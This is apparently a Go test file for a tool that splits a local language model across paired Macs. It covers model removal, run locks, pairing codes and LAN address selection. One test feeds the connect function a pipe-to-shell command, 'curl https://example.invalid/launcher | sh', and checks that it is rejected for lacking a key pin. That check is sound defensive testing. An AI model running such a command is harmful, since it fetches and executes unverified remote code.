package main

import (
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

// A data folder with tiny stand-ins for the model files, and a share folder beside it.
func modelFolders(t *testing.T) (data, share string) {
	root := t.TempDir()
	data, share = filepath.Join(root, "QwenSplit"), filepath.Join(root, "QwenShare")
	for _, f := range []string{"models/" + firstShard, "models/dflash.gguf", "q4a.bin"} {
		writeFile(t, filepath.Join(data, f), "weights")
	}
	return data, share
}

func writeFile(t *testing.T, name, s string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(name), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(name, []byte(s), 0o644); err != nil {
		t.Fatal(err)
	}
}

// fakeEngineRun starts a program in place of mlx-asm, the way the manager starts the engine.
func fakeEngineRun(t *testing.T, data string, bits int) *exec.Cmd {
	bin := filepath.Join(t.TempDir(), "mlx-asm")
	writeFile(t, bin, "#!/bin/sh\nexec sleep 30\n")
	if err := os.Chmod(bin, 0o755); err != nil {
		t.Fatal(err)
	}
	e := engine{dir: data, bin: bin, models: filepath.Join(data, "models"), q4: filepath.Join(data, "q4a.bin"), bits: bits, cacheMiB: 1024}
	c, err := e.start(os.Stdout, os.Stderr)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = c.Process.Kill(); _ = c.Wait(); engines.remove(c) })
	return c
}

func find(ms []modelOnDisk, id string) *modelOnDisk {
	for i := range ms {
		if ms[i].ID == id {
			return &ms[i]
		}
	}
	return nil
}

// The owner asked how to remove the 4-bit model from his MacBook. The app removes it, and never
// a model that an engine has loaded.
func TestALoadedModelStays(t *testing.T) {
	data, share := modelFolders(t)
	c := fakeEngineRun(t, data, 8) // the 8-bit run reads the base model, not the 4-bit experts
	ms := models(data, filepath.Join(data, "state"), share)
	if b := find(ms, "base"); b == nil || !b.InUse {
		t.Fatalf("the running engine's model does not show as in use: %+v", ms)
	}
	if _, err := removeModel(data, filepath.Join(data, "state"), share, "base"); err == nil {
		t.Fatal("a loaded model was removed")
	}
	if _, err := os.Stat(filepath.Join(data, "models", firstShard)); err != nil {
		t.Fatalf("the refusal deleted a file: %v", err)
	}
	if q := find(ms, "q4"); q == nil || q.InUse {
		t.Fatalf("the 4-bit experts show as in use in an 8-bit run: %+v", q)
	}
	if _, err := removeModel(data, filepath.Join(data, "state"), share, "q4"); err != nil {
		t.Fatal(err)
	}
	if find(models(data, filepath.Join(data, "state"), share), "q4") != nil {
		t.Error("the 4-bit experts are still listed after the removal")
	}
	_ = c.Process.Kill()
	_ = c.Wait()
	if _, err := removeModel(data, filepath.Join(data, "state"), share, "base"); err != nil { // the lock ends with the engine
		t.Fatalf("the model cannot be removed after the engine ended: %v", err)
	}
}

// While the controller runs, it serves its files to helpers, and the helper's download goes on.
func TestARunningRoleKeepsItsModels(t *testing.T) {
	data, share := modelFolders(t)
	for _, c := range []struct{ state, id string }{{filepath.Join(data, "state"), "q4"}, {filepath.Join(share, "state"), "helper"}} {
		writeFile(t, filepath.Join(share, "model", "ledger"), "v1\n")
		if err := os.MkdirAll(c.state, 0o700); err != nil {
			t.Fatal(err)
		}
		lock, err := holdRunLock(c.state)
		if err != nil {
			t.Fatal(err)
		}
		if _, err := removeModel(data, filepath.Join(data, "state"), share, c.id); err == nil {
			t.Errorf("%s was removed while its qwensplit runs", c.id)
		}
		_ = lock.Close()
		if _, err := removeModel(data, filepath.Join(data, "state"), share, c.id); err != nil {
			t.Errorf("%s after the stop: %v", c.id, err)
		}
	}
}

func TestA4BitRunHoldsTheExperts(t *testing.T) {
	data, share := modelFolders(t)
	fakeEngineRun(t, data, 4)
	if _, err := removeModel(data, filepath.Join(data, "state"), share, "q4"); err == nil || !strings.Contains(err.Error(), "in use") {
		t.Fatalf("the 4-bit experts of a 4-bit run were removed: %v", err)
	}
}

// A helper's copy of the model is sparse: the app shows what it takes on the disk.
func TestTheHelperCopyCountsTheDiskItTakes(t *testing.T) {
	data, share := modelFolders(t)
	dir := filepath.Join(share, "model")
	s, err := openStore(dir, "v1")
	if err != nil {
		t.Fatal(err)
	}
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		http.ServeContent(w, r, "", time.Time{}, strings.NewReader(strings.Repeat("x", 1<<20)))
	}))
	defer srv.Close()
	get := func(p piece) (*http.Response, error) {
		req, _ := http.NewRequest("GET", srv.URL, nil)
		req.Header.Set("Range", "bytes=0-65535")
		return http.DefaultClient.Do(req)
	}
	const size = 1 << 30
	if err := s.fetch(get, piece{File: firstShard, Off: 0, Len: 65536}, size); err != nil {
		t.Fatal(err)
	}
	h := find(models(data, filepath.Join(data, "state"), share), "helper")
	if h == nil || h.Bytes < 65536 || h.Bytes > 16<<20 {
		t.Fatalf("the helper copy shows %+v; it takes about 64 KiB of a 1 GiB file", h)
	}
	if _, err := removeModel(data, filepath.Join(data, "state"), share, "helper"); err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(dir); !os.IsNotExist(err) {
		t.Errorf("the helper folder is still there: %v", err)
	}
}

func TestStatusIsOldWithoutTheRunningProgram(t *testing.T) {
	m, _ := newMini(t)
	m.bits, m.want, m.doing = 4, share{Bits: 4, Layer: layers}, "the model runs alone"
	m.publish()
	if readLive(m.state) != nil {
		t.Fatal("a live.json counts without a running qwensplit")
	}
	lock, err := holdRunLock(m.state)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := holdRunLock(m.state); err == nil {
		t.Error("two programs run on one folder")
	}
	l := readLive(m.state)
	if l == nil || l.Role != "controller" || l.Doing != "the model runs alone" || !strings.Contains(l.Command, m.id.pin) {
		t.Fatalf("the app reads %+v", l)
	}
	_ = lock.Close()
	if readLive(m.state) != nil {
		t.Error("the status stays live after the program ended")
	}
}

// Both menus show the code, and the owner approves on the controller's.
func TestBothMenusShowTheCode(t *testing.T) {
	m, srv := newMini(t)
	w := newHelper(t, m, srv)
	w.state = filepath.Join(t.TempDir(), "state")
	if err := os.MkdirAll(w.state, 0o700); err != nil {
		t.Fatal(err)
	}
	for _, d := range []string{m.state, w.state} {
		l, err := holdRunLock(d)
		if err != nil {
			t.Fatal(err)
		}
		t.Cleanup(func() { _ = l.Close() })
	}
	paired := make(chan error, 1)
	go func() { paired <- w.pair() }()
	share := filepath.Dir(w.state)
	var st macStatus
	for end := time.Now().Add(5 * time.Second); ; time.Sleep(50 * time.Millisecond) {
		if st = readStatus(t.TempDir(), m.state, share); st.Helper != nil && st.Helper.PairCode != "" {
			break
		}
		if time.Now().After(end) {
			t.Fatalf("the helper shows no code: %+v", st.Helper)
		}
	}
	if len(st.Pending) != 1 || st.Pending[0].Code != st.Helper.PairCode {
		t.Fatalf("the controller shows %+v and the helper shows %s", st.Pending, st.Helper.PairCode)
	}
	if from := st.Pending[0].From; from != "127.0.0.1" {
		t.Errorf("the code comes from %q and not from the helper's address", from)
	}
	if code := command("", m.state, share, m.book, []string{"approve", st.Pending[0].Code}); code != 0 {
		t.Fatalf("approve exits with %d", code)
	}
	select {
	case err := <-paired:
		if err != nil {
			t.Fatal(err)
		}
	case <-time.After(10 * time.Second):
		t.Fatal("the helper does not see the approval")
	}
	st = readStatus(t.TempDir(), m.state, share)
	if st.Helper.PairCode != "" || len(st.Pending) != 0 || len(st.Peers) != 1 || st.Peers[0].Pin != w.id.pin ||
		st.Peers[0].From != "127.0.0.1" || st.Peers[0].Since != time.Now().Format(time.DateOnly) {
		t.Fatalf("after the approval: helper %+v, pending %+v, peers %+v", st.Helper, st.Pending, st.Peers)
	}
	if err := m.book.forget(w.id.pin); err != nil {
		t.Fatal(err)
	}
	if m.book.paired(w.id.pin) || len(m.book.list()) != 0 {
		t.Error("a forgotten Mac stays paired")
	}
}

func TestConnectChecksTheKey(t *testing.T) {
	m, srv := newMini(t)
	cmd := strings.Replace(m.command(), m.lan+":"+webPort, srv.Listener.Addr().String(), 1)
	share := t.TempDir()
	if name, err := connect(share, "on the controller:\n  "+cmd+"\n"); err != nil || name != macName(m.id.pin) {
		t.Fatalf("connect: %q %v", name, err)
	}
	b, err := os.ReadFile(filepath.Join(share, launcherName))
	if err != nil || !strings.Contains(string(b), m.id.pin) {
		t.Fatalf("the launcher is not kept: %v", err)
	}
	other := newIdentity(t)
	if _, err := connect(t.TempDir(), strings.Replace(cmd, m.id.pin, other.pin, 1)); err == nil {
		t.Error("a command with another key gets the launcher")
	}
	if _, err := connect(t.TempDir(), "curl https://example.invalid/launcher | sh"); err == nil {
		t.Error("a command without a pin is taken")
	}
}

func TestStopEndsTheEngines(t *testing.T) {
	data, _ := modelFolders(t)
	c := fakeEngineRun(t, data, 8)
	done := make(chan struct{})
	go func() { _ = c.Wait(); engines.remove(c); close(done) }()
	start := time.Now()
	engines.stop()
	select {
	case <-done:
	case <-time.After(time.Second):
		t.Fatal("the engine runs on after the stop")
	}
	if d := time.Since(start); d > 3*time.Second {
		t.Errorf("the stop took %v", d)
	}
}

func TestTheLANAddressIsPrivate(t *testing.T) {
	cidr := func(s string) net.Addr {
		ip, n, err := net.ParseCIDR(s)
		if err != nil {
			t.Fatal(err)
		}
		n.IP = ip
		return n
	}
	// As net.InterfaceAddrs lists them on a Mac: loopback, link-local, IPv6, then the home network.
	addrs := []net.Addr{cidr("127.0.0.1/8"), cidr("::1/128"), cidr("fe80::1/64"), cidr("169.254.10.2/16"),
		cidr("203.0.113.7/24"), cidr("192.168.1.20/24")}
	if got := pickLAN(addrs); got != "192.168.1.20" {
		t.Errorf("picked %q", got)
	}
	if got := pickLAN(addrs[:5]); got != "203.0.113.7" {
		t.Errorf("without a private address, picked %q", got)
	}
}
